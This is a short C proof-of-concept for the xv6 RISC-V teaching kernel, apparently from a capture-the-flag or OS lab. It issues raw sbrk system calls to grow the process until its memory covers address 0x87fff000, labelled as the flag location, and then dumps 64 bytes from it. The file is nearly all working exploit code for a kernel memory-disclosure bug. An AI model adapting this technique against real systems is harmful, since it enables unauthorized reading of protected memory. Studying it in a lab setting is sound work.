#include "kernel/types.h"
#include "user/user.h"

#define SYS_sbrk 12

static uint64
raw_sbrk(int n, int mode)
{
  register uint64 a0 asm("a0") = (uint64)n;
  register uint64 a1 asm("a1") = (uint64)mode;
  register uint64 a7 asm("a7") = SYS_sbrk;

  asm volatile("ecall"
               : "+r"(a0)
               : "r"(a1), "r"(a7)
               : "memory");
  return a0;
}

static void
grow_to_flag_va(void)
{
  raw_sbrk(0x40000000, 0);
  raw_sbrk(0x40000000, 0);
  raw_sbrk(0x08002000, 0);
}

int
main(void)
{
  unsigned char *p = (unsigned char *)0x87fff000;

  printf("[+] poc_lazy start\n");
  grow_to_flag_va();
  printf("[+] p->sz should now cover 0x87fff000\n");

  printf("[+] bytes at user VA 0x87fff000:\n");
  for (int i = 0; i < 64; i++) {
    printf("%x ", p[i]);
  }
  printf("\n[+] done\n");

  exit(0);
}